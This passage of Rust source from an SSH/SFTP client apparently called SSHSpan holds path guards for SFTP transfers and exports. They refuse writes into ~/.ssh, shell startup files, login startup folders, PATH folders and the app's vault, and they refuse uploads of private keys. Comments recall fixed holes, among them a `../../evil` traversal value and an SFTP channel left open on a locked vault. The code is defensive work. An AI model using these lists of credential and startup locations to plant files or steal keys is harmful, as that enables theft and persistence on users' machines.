            return Some("SSHSpan's own program or data files");
        }
        None
    }
}

/// What a write into SSHSpan's own program or data folders is refused with.
const APP_FILES_REFUSAL: &str = "SSHSpan's own program and data folders (where it is installed, its caches and the webview's profile) are off-limits for SFTP downloads and local changes.";

/// What a write into `~/.ssh` is refused with.
const SSH_DIR_WRITE_REFUSAL: &str =
    "The ~/.ssh folder is off-limits for SFTP downloads and local changes.";

/// What an upload of a private-key export or vault backup SSHSpan wrote is
/// refused with.
const OWN_EXPORT_READ_REFUSAL: &str =
    "Private keys and backups that SSHSpan exported cannot be uploaded.";

/// The config row that keeps [`OWN_SECRET_EXPORTS`] across restarts.
const OWN_SECRET_EXPORTS_KEY: &str = "own_secret_exports";

/// The most exports remembered; the oldest are forgotten first.
const OWN_SECRET_EXPORTS_MAX: usize = 256;

/// A secret file SSHSpan itself wrote: where, and - where the platform says
/// it - which file ((device, inode)), so a rename or a link of it is still it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct OwnSecretExport {
    path: PathBuf,
    identity: Option<FileIdentity>,
}

/// (device, inode, length, modified seconds, modified nanoseconds). The
/// length and time are what stop a *reused* inode - the number a deleted
/// export leaves behind - from claiming an unrelated file as the export,
/// while a rename or a hard link of the export (same file, same bytes, same
/// time) still matches.
type FileIdentity = (u64, u64, u64, i64, i64);

/// The private-key exports and vault backups SSHSpan wrote. They hold plaintext
/// private keys or the sealed vault, so - like `~/.ssh` and the vault
/// database - the renderer cannot make an upload of them: the upload read
/// rule ([`SensitiveLocations::read_refusal`]) refuses them wherever the
/// user saved them (Downloads by default). Read live, not from the cached
/// [`SensitiveLocations`]: an export is covered the moment it is written.
static OWN_SECRET_EXPORTS: std::sync::Mutex<Vec<OwnSecretExport>> =
    std::sync::Mutex::new(Vec::new());

fn file_identity(path: &std::path::Path) -> Option<FileIdentity> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        std::fs::metadata(path)
            .ok()
            .map(|m| (m.dev(), m.ino(), m.len(), m.mtime(), m.mtime_nsec()))
    }
    #[cfg(not(unix))]
    {
        let _ = path;
        None
    }
}

/// Remember the secret file just written at `path` (in memory), whatever its
/// name or folder. Returns the list to persist.
fn remember_own_secret_export(path: &std::path::Path) -> Vec<PathBuf> {
    let entry = OwnSecretExport {
        path: resolved_local_path(path),
        identity: file_identity(path),
    };
    let mut list = OWN_SECRET_EXPORTS
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    list.retain(|e| e.path != entry.path);
    list.push(entry);
    let excess = list.len().saturating_sub(OWN_SECRET_EXPORTS_MAX);
    list.drain(..excess);
    list.iter().map(|e| e.path.clone()).collect()
}

/// Record a private-key export or vault backup SSHSpan just wrote to `path`:
/// remembered now, and kept in the vault's config for the next start. A
/// database error is logged - the file is covered for this run regardless.
pub(crate) fn record_own_secret_export(db: &crate::db::Database, path: &std::path::Path) {
    let paths = remember_own_secret_export(path);
    let text: Vec<String> = paths.iter().map(|p| p.display().to_string()).collect();
    let saved = serde_json::to_string(&text)
        .map_err(|e| e.to_string())
        .and_then(|json| {
            db.set_config(OWN_SECRET_EXPORTS_KEY, &json)
                .map_err(|e| e.to_string())
        });
    if let Err(e) = saved {
        log::warn!("[sshspan] the exported file could not be remembered for the next start: {e}");
    }
}

/// Load the exports of earlier runs (at startup).
pub(crate) fn load_own_secret_exports(db: &crate::db::Database) {
    let Ok(Some(json)) = db.get_config(OWN_SECRET_EXPORTS_KEY) else {
        return;
    };
    let Ok(paths) = serde_json::from_str::<Vec<String>>(&json) else {
        return;
    };
    for path in paths {
        let path = PathBuf::from(path);
        let mut list = OWN_SECRET_EXPORTS
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if !list.iter().any(|e| e.path == path) {
            let identity = file_identity(&path);
            list.push(OwnSecretExport { path, identity });
        }
    }
}

/// Whether `path` is a secret file SSHSpan wrote: the same path, or the same
/// file under another name. A comparison against the list in memory, plus one
/// stat of `path` while the list is not empty.
fn is_own_secret_export(path: &std::path::Path) -> bool {
    let list = OWN_SECRET_EXPORTS
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    if list.is_empty() {
        return false;
    }
    let identity = file_identity(path);
    list.iter().any(|e| {
        super::path_starts_with(path, &e.path) && super::path_starts_with(&e.path, path)
            || (identity.is_some() && identity == e.identity)
    })
}

/// What an upload of anything in `~/.ssh` but a public key is refused with.
const SSH_DIR_READ_REFUSAL: &str =
    "Private keys and other files in ~/.ssh cannot be uploaded (public .pub keys can).";

/// What a write to a folder on the PATH, or to settings that run commands,
/// is refused with.
const PROGRAM_SETTINGS_REFUSAL: &str = "Your folders on the PATH and settings that run commands (git, vim, emacs, Office, Windows Terminal, ...) are off-limits for SFTP downloads and local changes.";

/// What a write to the XDG user-dirs settings is refused with.
const FOLDER_SETTINGS_REFUSAL: &str = "Your folder settings (user-dirs.dirs, user-dirs.locale) are off-limits for SFTP downloads and local changes.";

/// What a write to the file-type and link handler settings is refused with.
const HANDLER_SETTINGS_REFUSAL: &str = "Your file-type and link handler settings (mimeapps.list and the applications folder) are off-limits for SFTP downloads and local changes.";

/// What a text export into SSHSpan's data folder (the vault) is refused
/// with. (`validate_export_path` refuses it first, in words of its own.)
const EXPORT_VAULT_REFUSAL: &str =
    "The application data directory is off-limits for exports - choose another folder.";

/// What a text export into SSHSpan's configuration folder is refused with.
const EXPORT_MANAGED_CONFIG_REFUSAL: &str =
    "SSHSpan's own configuration folder is off-limits for exports - choose another folder.";

/// What a text export into `~/.ssh` is refused with.
const EXPORT_SSH_DIR_REFUSAL: &str =
    "The ~/.ssh folder is off-limits for exports - choose another folder.";

/// What a text export to a folder on the PATH, or to settings that run
/// commands, is refused with.
const EXPORT_PROGRAM_SETTINGS_REFUSAL: &str = "Your folders on the PATH and settings that run commands (git, vim, emacs, Office, Windows Terminal, ...) are off-limits for exports - choose another file.";

/// What a text export to the XDG user-dirs settings is refused with.
const EXPORT_FOLDER_SETTINGS_REFUSAL: &str = "Your folder settings (user-dirs.dirs, user-dirs.locale) are off-limits for exports - choose another file.";

/// What a text export to the handler settings is refused with.
const EXPORT_HANDLER_SETTINGS_REFUSAL: &str = "Your file-type and link handler settings (mimeapps.list and the applications folder) are off-limits for exports - choose another file.";

/// What a text export into SSHSpan's own program or data folders is refused
/// with.
const EXPORT_APP_FILES_REFUSAL: &str = "SSHSpan's own program and data folders (where it is installed, its caches and the webview's profile) are off-limits for exports - choose another folder.";

/// The kind of place a write may never go ([`SensitiveLocations::write_hit`]),
/// and what a write there is refused with - in the words of a download (or a
/// local change) or of an export.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum WriteHit {
    /// SSHSpan's data folder (the vault).
    Vault,
    /// SSHSpan's configuration folder.
    ManagedConfig,
    /// `~/.ssh`.
    SshDir,
    /// A folder whose contents run at login.
    StartupFolder,
    /// A shell startup file or folder.
    ShellStartup,
    /// A folder on the PATH, or settings that run commands.
    ProgramSettings,
    /// The XDG user-dirs settings.
    FolderSettings,
    /// The file-type and link handler associations.
    HandlerSettings,
    /// SSHSpan's own program or data folders.
    AppFiles,
}

impl WriteHit {
    /// What a download - or a local change - is refused with.
    fn download_refusal(self) -> &'static str {
        match self {
            Self::Vault => VAULT_REFUSAL,
            Self::ManagedConfig => MANAGED_CONFIG_REFUSAL,
            Self::SshDir => SSH_DIR_WRITE_REFUSAL,
            Self::StartupFolder => STARTUP_DIRS_REFUSAL,
            Self::ShellStartup => SHELL_STARTUP_REFUSAL,
            Self::ProgramSettings => PROGRAM_SETTINGS_REFUSAL,
            Self::FolderSettings => FOLDER_SETTINGS_REFUSAL,
            Self::HandlerSettings => HANDLER_SETTINGS_REFUSAL,
            Self::AppFiles => APP_FILES_REFUSAL,
        }
    }

    /// What a text export is refused with.
    fn export_refusal(self) -> &'static str {
        match self {
            Self::Vault => EXPORT_VAULT_REFUSAL,
            Self::ManagedConfig => EXPORT_MANAGED_CONFIG_REFUSAL,
            Self::SshDir => EXPORT_SSH_DIR_REFUSAL,
            Self::StartupFolder => EXPORT_STARTUP_DIRS_REFUSAL,
            Self::ShellStartup => EXPORT_SHELL_STARTUP_REFUSAL,
            Self::ProgramSettings => EXPORT_PROGRAM_SETTINGS_REFUSAL,
            Self::FolderSettings => EXPORT_FOLDER_SETTINGS_REFUSAL,
            Self::HandlerSettings => EXPORT_HANDLER_SETTINGS_REFUSAL,
            Self::AppFiles => EXPORT_APP_FILES_REFUSAL,
        }
    }
}

/// What a write into a startup folder is refused with - a path picked in
/// the save dialog included.
const STARTUP_DIRS_REFUSAL: &str = "Startup folders (what is in them runs at login) are off-limits for SFTP downloads and local changes.";

/// What a write to a shell startup file or folder is refused with - a path
/// picked in the save dialog included.
const SHELL_STARTUP_REFUSAL: &str = "Shell startup files and folders (.bashrc, .profile, fish and PowerShell profiles, ...) are off-limits for SFTP downloads and local changes.";

/// What a text export to a startup folder, picked in the save dialog, is
/// refused with.
const EXPORT_STARTUP_DIRS_REFUSAL: &str =
    "Startup folders (what is in them runs at login) are off-limits for exports - choose another folder.";

/// What a text export to a shell startup file or folder, picked in the save
/// dialog, is refused with.
const EXPORT_SHELL_STARTUP_REFUSAL: &str = "Shell startup files and folders (.bashrc, .profile, fish and PowerShell profiles, ...) are off-limits for exports - choose another file.";

/// Why a text export may not be written to `path`, a path a human picked in
/// the native save dialog (`super::system_write_text_file`: the public-key
/// and the audit-log export). The renderer suggested the name and supplies
/// the text, so the rule is the write deny-list of every other write
/// ([`SensitiveLocations::write_hit`] - a dialog-picked download's too), in
/// the words of an export. The path is judged in its literal and its
/// resolved spelling.
pub(crate) fn export_target_refusal(
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<&'static str> {
    export_refusal(path, sensitive, false)
}

/// Why a file SSHSpan itself makes - a private-key export, a vault backup -
/// may not be written to `path`, picked in the native save dialog: the same
/// write deny-list in the words of an export ([`export_target_refusal`]),
/// except `~/.ssh`. Exporting a private key to `~/.ssh/id_...` is ordinary,
/// and these files are SSHSpan's own, not text a renderer supplies. The
/// dialog suggests the key's name, which may be `.bashrc`.
pub(crate) fn own_export_refusal(
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<&'static str> {
    export_refusal(path, sensitive, true)
}

/// The write deny-list on an export to `path`, judged in its literal and its
/// resolved spelling, in the words of an export; `~/.ssh` allowed when
/// `ssh_dir_allowed`.
fn export_refusal(
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
    ssh_dir_allowed: bool,
) -> Option<&'static str> {
    let resolved = resolved_local_path(path);
    let spellings = [resolved.as_path(), path];
    let hit = spellings
        .iter()
        .find_map(|p| sensitive.write_hit_with(p, ssh_dir_allowed));
    hit.map(WriteHit::export_refusal)
}

/// `dunce::canonicalize` - the one way the local-path rules resolve a path, so
/// the tests can count how often that happens (each is several syscalls, and
/// a per-FILE resolution made big folder transfers crawl).
fn canonical(p: &std::path::Path) -> std::io::Result<PathBuf> {
    #[cfg(test)]
    tests::count_resolution();
    dunce::canonicalize(p)
}

/// `path` with symlinks resolved as far as the filesystem allows: the whole
/// path when it exists, otherwise its deepest existing ancestor, resolved,
/// with the rest joined on - a not-yet-existing target (a download, a folder
/// the queue will create) resolves through whatever above it exists, so a
/// link to `~/.ssh` cannot hide behind levels that do not exist yet. (Only the
/// parent used to be tried.) dunce::canonicalize (not std::fs::canonicalize):
/// on Windows std returns a `\\?\`-prefixed path, and `Path::starts_with`
/// compares prefix components exactly, so a verbatim path NEVER matched the
/// plain `C:\Users\...` app-data dir - the guard fired only for paths that did
/// not exist yet, i.e. it was inverted exactly where a write could succeed.
/// dunce keeps existing paths in the plain form so both shapes compare (and
/// for a path dunce keeps verbatim - one longer than 260 characters -
/// [`super::path_starts_with`] compares the prefix by its plain form).
fn resolved_local_path(p: &std::path::Path) -> PathBuf {
    let mut existing = p;
    let mut rest: Vec<&std::ffi::OsStr> = Vec::new();
    loop {
        if let Ok(real) = canonical(existing) {
            return rest.iter().rev().fold(real, |path, part| path.join(part));
        }
        match (existing.parent(), existing.file_name()) {
            (Some(parent), Some(name)) => {
                rest.push(name);
                existing = parent;
            }
            _ => return p.to_path_buf(),
        }
    }
}

/// Guard every renderer-supplied local filesystem target against the app
/// data directory, system directories and - depending on `access` - the
/// sensitive locations in [`SensitiveLocations`]. Runs for BOTH directions: a
/// download must not write there, and an upload must not read the vault (or
/// other app-private files) out to a server. The app data rule mirrors
/// `validate_export_path`; the system-dir rule uses the same list, so a
/// (hypothetically compromised) renderer cannot aim SFTP transfers at
/// `C:\Windows`, `/etc`, or friends either.
///
/// The target is judged in its literal spelling and resolved through the
/// deepest part of it that exists: the parent may not exist yet (the queue
/// path creates it later) and the target may already exist. The commands
/// pass the locations they resolved ([`validate_sftp_local_path_with`]); this
/// form, with this machine's locations, is the tests'.
#[cfg(test)]
fn validate_sftp_local_path(path: &str, access: LocalAccess) -> CmdResult<()> {
    validate_sftp_local_path_with(path, access, &SensitiveLocations::current())
}

fn validate_sftp_local_path_with(
    path: &str,
    access: LocalAccess,
    sensitive: &SensitiveLocations,
) -> CmdResult<()> {
    match local_path_refusal(std::path::Path::new(path), access, sensitive) {
        Some(why) => Err(CmdError(why)),
        None => Ok(()),
    }
}

/// Why `p` is refused for `access`, if it is - the rule
/// [`validate_sftp_local_path_with`] applies.
fn local_path_refusal(
    p: &std::path::Path,
    access: LocalAccess,
    sensitive: &SensitiveLocations,
) -> Option<String> {
    if let Some(why) = local_path_shape_refusal(p) {
        return Some(why.to_string());
    }
    // Every rule is judged on the RESOLVED path (through the deepest part
    // that exists) and on the literal one, so neither a symlinked folder
    // nor a not-yet-existing target slips past.
    let resolved = resolved_local_path(p);
    sensitive
        .path_refusal(p, &resolved, access)
        .map(str::to_string)
}

/// Whether `path` is in a system folder of this machine, by the rule that
/// refuses local paths: `edit_temp_dir` must not stage there.
pub(crate) fn in_system_dir(path: &std::path::Path) -> bool {
    SensitiveLocations::current().in_system_dir(path)
}

/// A renderer-supplied local path must be absolute and free of `..`.
fn local_path_shape_refusal(p: &std::path::Path) -> Option<&'static str> {
    if !p.is_absolute() {
        return Some("Local path must be absolute.");
    }
    // `..` is resolved before the disk is consulted (Windows always, and
    // `create_dir_all` walks through it), so `<home>/x/../.ssh` reached
    // `~/.ssh` while neither spelling matched the deny-list.
    if p.components()
        .any(|c| matches!(c, std::path::Component::ParentDir))
    {
        return Some("Local paths must not contain \"..\" - use the folder's full path instead.");
    }
    None
}

/// Non-erroring form of the read rule for DESCENDANT filtering (A6-02) and
/// for a link an upload follows: `validate_sftp_local_path_with` gates the
/// user-selected ROOT of an upload, but a recursive walk enqueues descendants
/// without re-checking, so an allowed ancestor that CONTAINS app data (or a
/// symlink to a protected file) would upload the vault database - or, with
/// the home directory as the root, everything under `~/.ssh` but the public
/// keys. This predicate answers "is this exact path, or the canonical target
/// it resolves to, protected?" Symlinked files are checked against their
/// canonical target, closing the symlink-to-vault gap.
fn is_protected_upload_source(path: &std::path::Path) -> bool {
    protected_upload_source(path, &SensitiveLocations::current()).is_some()
}

/// Why `path` (and the target it resolves to) may not be uploaded, if so.
fn protected_upload_source(
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<&'static str> {
    // Canonicalize resolves the final symlink component too, so a symlink to
    // the vault DB is recognized by its target.
    let normalized = canonical(path).unwrap_or_else(|_| path.to_path_buf());
    sensitive.path_refusal(path, &normalized, LocalAccess::Read)
}

#[cfg(test)]
fn is_protected_upload_source_with(path: &std::path::Path, sensitive: &SensitiveLocations) -> bool {
    protected_upload_source(path, sensitive).is_some()
}

/// Why a local path built from REMOTE names - a file or folder of a folder
/// download, an edit session's staged copy - must not be written, if it must
/// not (A6-02). Only the destination folder used to be checked, so a remote
/// folder holding `.bashrc` or `.ssh/authorized_keys`, downloaded into the
/// home folder, wrote exactly those. The path must be a plain chain of usable
/// names below `root` - no `..`, root, drive or share, no NUL or other
/// control character, no Windows device name, nothing Windows would rename
/// on disk - and the final path passes the write deny-list.
fn derived_local_refusal(
    root: &std::path::Path,
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<String> {
    derived_local_refusal_under(&resolved_local_path(root), root, path, sensitive)
}

/// [`derived_local_refusal`] with `root`'s resolved spelling already known
/// (a folder download resolves its destination once).
fn derived_local_refusal_under(
    root_resolved: &std::path::Path,
    root: &std::path::Path,
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<String> {
    let plain = path.strip_prefix(root).is_ok_and(|rel| {
        rel.components().all(|c| match c {
            std::path::Component::Normal(name) => name.to_str().is_some_and(is_plain_local_name),
            _ => false,
        })
    });
    if !plain {
        return Some(
            "its local path would not be a plain file name inside the destination folder"
                .to_string(),
        );
    }
    // Follow existing ancestors BEFORE creating anything: an already-planted
    // link can point outside the destination, even when the file or the rest
    // of the folder chain does not exist yet.
    let resolved = resolved_local_path(path);
    if !super::path_starts_with(&resolved, root_resolved) {
        return Some("its local path resolves outside the destination folder".to_string());
    }
    if let Some(why) = local_path_shape_refusal(path) {
        return Some(why.to_string());
    }
    sensitive
        .path_refusal(path, &resolved, LocalAccess::Write)
        .map(str::to_string)
}

/// A name the sanitizer leaves as it is - one it produced included (it is
/// idempotent, see [`sanitize_remote_name`]).
fn is_plain_local_name(name: &str) -> bool {
    sanitize_remote_name(name).as_deref() == Some(name)
}

/// The write deny-list on a queued download's final local path, re-checked
/// when the transfer starts: a job can be resumed long after it was queued
/// (after a reconnect, after a restart). The protected locations are reused
/// between jobs (see [`SensitiveLocations::current`]), so this resolves the
/// job's own path only.
pub(crate) fn local_write_refusal(path: &std::path::Path) -> Option<String> {
    local_write_refusal_with(path, &SensitiveLocations::current())
}

fn local_write_refusal_with(
    path: &std::path::Path,
    sensitive: &SensitiveLocations,
) -> Option<String> {
    local_path_refusal(path, LocalAccess::Write, sensitive)
}

/// The rule [`sftp_download`] applies to its target: the base rules and the
/// full write deny-list, for a path the user picked in the native save
/// dialog (`granted`, [`LocalAccess::DialogWrite`]) and a renderer-supplied
/// one alike.
fn check_download_target(
    local: &str,
    granted: bool,
    sensitive: &SensitiveLocations,
) -> CmdResult<()> {
    let access = if granted {
        LocalAccess::DialogWrite
    } else {
        LocalAccess::Write
    };
    validate_sftp_local_path_with(local, access, sensitive)
}

/// Where an edit session stages its copy of `file_name`: a fresh, unguessable
/// name directly inside `temp_dir`, re-checked like every other local path a
/// remote name leads to. The prefix used to be the first 8 BYTES of the
/// renderer-supplied session id, verbatim: `../../evil` put the copy two
/// folders up, and a multi-byte character at byte 8 panicked the command.
/// Only letters, digits and `-` of it are kept now.
fn edit_stage_path(
    temp_dir: &std::path::Path,
    session_id: &str,
    file_name: &str,
    sensitive: &SensitiveLocations,
) -> Result<PathBuf, String> {
    let prefix: String = session_id
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '-')
        .take(8)
        .collect();
    let prefix = if prefix.is_empty() { "edit" } else { &prefix };
    let path = temp_dir.join(format!("{prefix}-{}", staged_file_name(file_name)));
    match derived_local_refusal(temp_dir, &path, sensitive) {
        None => Ok(path),
        Some(why) => Err(format!(
            "{file_name} cannot be opened for editing: the local copy at {} is refused ({why}).",
            path.display()
        )),
    }
}

/// Refuse anything that touches a remote filesystem while the vault is locked.
///
/// SECURITY: `terminal_connect` and `server_test` both check this; no `sftp_*`
/// command did. Locking is the app's answer to an unattended machine, and it
/// promises to end remote access for whoever is at the screen (files that are in
/// the queue already go on) - but an SFTP channel lives on its own russh
/// channel, so it survived the shell teardown and every listing, download,
/// upload and delete kept working against a "locked" vault.
fn require_unlocked(app: &AppHandle) -> CmdResult<()> {
    if super::vault_password(app)?.is_empty() {
        return Err(CmdError("Vault is locked.".into()));
    }
    Ok(())
}

fn sftp_from_session(
    app: &AppHandle,
    session_id: &str,
) -> Result<Arc<crate::sftp::session::SftpSession>, CmdError> {
    // Single choke point: every command that reaches the remote filesystem
    // resolves its session here, so the gate belongs here rather than in ~40
    // command bodies where one would eventually be missed.
    require_unlocked(app)?;
    app.state::<SftpRegistry>()
        .get(session_id)
        .ok_or_else(|| CmdError("SFTP is not open for this session - switch to SFTP first.".into()))
}

/// Render a russh-sftp error as a clean, single-layer message.
///
/// russh-sftp's `Status` Display is "{status_code}: {error_message}", which
/// for a bare SSH_FXP_FAILURE with no message becomes "Failure: " (or
/// "Failure: Failure" when the server echoes the code name as the message).
/// Re-wrapping that in "download failed: ..." produced the user-facing
/// "download failed: Failure: Failure" toast that hid the real cause.
/// This helper surfaces the status code meaningfully instead.
pub(crate) fn sftp_error_detail(e: russh_sftp::client::error::Error) -> String {
    match e {
        russh_sftp::client::error::Error::Status(status) => {
            let code = status.status_code as u32;
            let msg = status.error_message.trim();
            // A message that just repeats the code name ("Failure") adds nothing.
            let code_name = status.status_code.to_string();
            if msg.is_empty() || msg == code_name {
                if status.status_code == russh_sftp::protocol::StatusCode::Failure {
                    // The name tells no reason, so say that none was given.
                    format!("SFTP server returned {code_name} (code {code}) with no further detail")
                } else {
                    format!("{code_name} (code {code})")
                }
            } else {
                format!("{code_name} (code {code}): {msg}")
            }
        }
        other => other.to_string(),
    }
}

/// `CmdError` wrapper around [`sftp_error_detail`] with a stage prefix.
fn describe_sftp_error(stage: &str, e: russh_sftp::client::error::Error) -> CmdError {
    CmdError(format!("{stage} failed: {}", sftp_error_detail(e)))
}

/// Read-loop error on an open SFTP file handle: russh-sftp surfaces raw
/// read failures as `std::io::Error` wrapping the protocol-level error
/// (e.g. a bare SSH_FX_FAILURE). Unwrap the wrapper's Display chain so the
/// message goes through [`sftp_error_detail`] instead of the raw doubled
/// "Failure: Failure" text.
pub(crate) fn describe_download_read_error(e: std::io::Error) -> CmdError {
    describe_sftp_io_error("download", e)
}

/// [`describe_download_read_error`] for any step on an open SFTP file handle
/// (`stage` names it): the protocol error inside the `std::io::Error`, said
/// once through [`sftp_error_detail`].
fn describe_sftp_io_error(stage: &str, e: std::io::Error) -> CmdError {
    use std::error::Error as _;
    // The client Error enum is private from the protocol module; match on
    // the Display text is fragile, so look at the wrapped error and its
    // source chain for the public client error type first, then fall back
    // to the raw message.
    let wrapped = e
        .get_ref()
        .map(|inner| inner as &(dyn std::error::Error + 'static));
    let mut src: Option<&(dyn std::error::Error + 'static)> = wrapped.or_else(|| e.source());
    let mut detail = None;
    while let Some(err) = src {
        if let Some(status) = err.downcast_ref::<russh_sftp::client::error::Error>() {
            detail = Some(sftp_error_detail(status.clone()));
            break;
        }
        src = err.source();
    }
    match detail {
        Some(d) => CmdError(format!("{stage} failed: {d}")),
        None => CmdError(format!("{stage} failed: {e}")),
    }
}

/// Open the SFTP subsystem on a live session (lazily, on first SFTP switch).
#[tauri::command]
pub async fn sftp_open(app: AppHandle, session_id: String) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    // The registry insert below is the commit point of a secret-consuming
    // operation (it hands out an authenticated channel), and it sits after
    // two awaits - so the generation must be re-checked there, like
    // terminal_connect and key_export_to_file do. Without it, a lock that
    // lands while the subsystem request is in flight leaves a live channel
    // registered in the locked vault, usable again after the next unlock.
    let generation = crate::commands::capture_vault_generation(&app)?;
    let shells = app.state::<StdArc<SessionRegistry>>();
    let sftp_tx = shells
        .get_sftp_tx(&session_id)
        .ok_or_else(|| CmdError("No such session.".into()))?;
    let (tx, rx) = tokio::sync::oneshot::channel();
    sftp_tx
        .send(tx)
        .map_err(|_| CmdError("Session is closing.".into()))?;
    let sftp = rx
        .await
        .map_err(|_| CmdError("Session closed before SFTP opened.".into()))?
        .map_err(|e| CmdError(e.to_string()))?;

    let cwd = sftp
        .canonicalize(".")
        .await
        .unwrap_or_else(|_| "/".to_string());
    crate::commands::require_generation_current(&app, generation)?;
    if !app
        .state::<SftpRegistry>()
        .insert(session_id, sftp, &shells)
    {
        return Err(CmdError("Session closed before SFTP opened.".into()));
    }
    Ok(serde_json::json!({ "ok": true, "cwd": cwd }))
}

/// A listed entry, remote or local (the local pane in dual-pane mode shares
/// this shape so the renderer can reuse one table renderer for both).
///
/// `is_link`, `permissions`, `uid` and `gid` all come for free off the same
/// listing response (SFTP's SSH_FXP_READDIR - like OpenSSH's local
/// `readdir(3)` - reports `lstat`-derived attributes for every entry, so a
/// symlink's own type bit and the owning ids are already in hand). None of
/// them costs an extra round trip; do not be tempted to "confirm" `is_link`
/// with a follow-up stat inside a listing loop - see [`sftp_resolve_link`]
/// for why that stays a separate, lazy, on-demand call instead.
///
/// `permissions` is the raw POSIX mode (type bits included, same encoding as
/// `st_mode`) - this file never formats `drwxr-xr-x` in Rust, the renderer
/// does. `user`/`group` symbolic names are deliberately absent: russh-sftp's
/// wire format for SFTPv3 attributes carries only numeric uid/gid (the
/// `FileAttributes.user`/`.group` fields exist on the struct but the crate's
/// READDIR/STAT deserializer always leaves them `None` - there is no wire
/// representation for them to come from), so exposing those fields here
/// would just be two more always-`null` keys in every entry.
#[derive(serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SftpEntry {
    pub name: String,
    pub is_dir: bool,
    pub is_link: bool,
    pub size: u64,
    pub modified_ms: Option<i64>,
    pub permissions: Option<u32>,
    pub uid: Option<u32>,
    pub gid: Option<u32>,
}

#[tauri::command]
pub async fn sftp_list_dir(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    let entries = list_entries(&sftp, &path).await?;
    Ok(serde_json::json!({ "ok": true, "entries": entries, "path": path }))
}

/// The entries of the remote folder `path` for [`sftp_list_dir`]: folders
/// first, then files, each alphabetical (case-insensitive).
async fn list_entries(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> CmdResult<Vec<SftpEntry>> {
    let mut entries: Vec<SftpEntry> = Vec::new();
    for entry in sftp
        .read_dir(path)
        .await
        .map_err(|e| describe_sftp_error("List", e))?
    {
        let name = entry.file_name().to_string();
        if name == "." || name == ".." {
            continue;
        }
        let md = entry.metadata();
        entries.push(SftpEntry {
            name,
            // lstat-derived, per the struct doc: a symlink to a directory
            // reports is_dir == false here, is_link == true. The renderer
            // resolves what it actually points at lazily, on demand.
            is_dir: md.is_dir(),
            is_link: md.is_symlink(),
            size: md.size.unwrap_or(0),
            modified_ms: md.mtime.map(|s| (s as i64) * 1000),
            permissions: md.permissions,
            uid: md.uid,
            gid: md.gid,
        });
    }
    // Dirs first, then files, each alphabetical (case-insensitive).
    entries.sort_by(|a, b| {
        b.is_dir
            .cmp(&a.is_dir)
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    Ok(entries)
}

/// Resolve what a symlink reported by [`sftp_list_dir`] actually points at.
/// Deliberately a separate, on-demand call rather than folded into the
/// listing: a directory with hundreds of symlinks would otherwise cost
/// hundreds of extra round trips just to draw icons.
///
/// A dangling symlink is a normal, expected outcome of browsing a remote
/// filesystem (not a bug in this app, not a transport failure) so it is
/// reported as `{ok: true, broken: true}`, never as a command `Err` - the
/// renderer should render a "broken link" state, not an error toast.
#[tauri::command]
pub async fn sftp_resolve_link(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    // Best-effort display target: REALPATH resolution, not a local path
    // component - never fed to `Path::join` or similar, only shown to the
    // user. Attempted even for a link that turns out broken (many servers
    // can still resolve the textual target even when the final component
    // doesn't exist), but its absence never blocks the isDir/broken answer.
    let target = sftp.canonicalize(&path).await.ok();
    // `metadata` (SSH_FXP_STAT) follows the link, unlike the `symlink_metadata`
    // (SSH_FXP_LSTAT) used elsewhere in this file to classify the link itself.
    match sftp.metadata(&path).await {
        Ok(md) => Ok(serde_json::json!({
            "ok": true,
            "isDir": md.is_dir(),
            "target": target,
            "broken": false,
        })),
        Err(_) => Ok(serde_json::json!({
            "ok": true,
            "isDir": false,
            "target": target,
            "broken": true,
        })),
    }
}

#[tauri::command]
pub async fn sftp_mkdir(
    app: AppHandle,
    session_id: String,
    path: String,
) -> CmdResult<serde_json::Value> {
    let sftp = sftp_from_session(&app, &session_id)?;
    remote_mkdir(&sftp, &path).await?;
    Ok(serde_json::json!({ "ok": true }))
}

/// Create the remote folder `path` ([`sftp_mkdir`]). Like every remote error
/// here, a failure is said once through [`describe_sftp_error`]: a bare SFTP
/// failure used to read "mkdir failed: Failure: Failure". That is all that a server
/// says of a name that is taken, so then the name is looked at.
async fn remote_mkdir(sftp: &crate::sftp::session::SftpSession, path: &str) -> CmdResult<()> {
    use russh_sftp::client::error::Error::Status;
    match sftp.create_dir(path).await {
        Ok(()) => Ok(()),
        Err(Status(_)) if matches!(remote_entry(sftp, path).await, Ok(Some(_))) => {
            Err(already_exists(path))
        }
        Err(e) => Err(describe_sftp_error("mkdir", e)),
    }
}

/// How many files of a folder are deleted at once, where no other user can swap it.
const DELETE_AT_ONCE: usize = 32;
/// How often the page hears how far a delete is, at most.
const DELETE_TOLD_EVERY: std::time::Duration = std::time::Duration::from_millis(250);

/// A delete on the server that runs.
struct RemoteDelete<'a> {
    sftp: &'a crate::sftp::session::SftpSession,
    /// Whether the user has stopped it.
    stopped: &'a (dyn Fn() -> bool + Sync),
    /// Hears how many entries are gone.
    tell: &'a (dyn Fn(u64) + Sync),
    deleted: std::sync::atomic::AtomicU64,
    /// The first request without an answer, and why. It ends the delete: the next one would only
    /// wait as long again. When it was a REMOVE, more can be gone than was counted.
    unanswered: std::sync::OnceLock<String>,
    /// The uid of the user who is logged in, when it is known.
    user: std::sync::OnceLock<u32>,
}

impl<'a> RemoteDelete<'a> {
    fn new(
        sftp: &'a crate::sftp::session::SftpSession,
        stopped: &'a (dyn Fn() -> bool + Sync),
        tell: &'a (dyn Fn(u64) + Sync),
    ) -> Self {
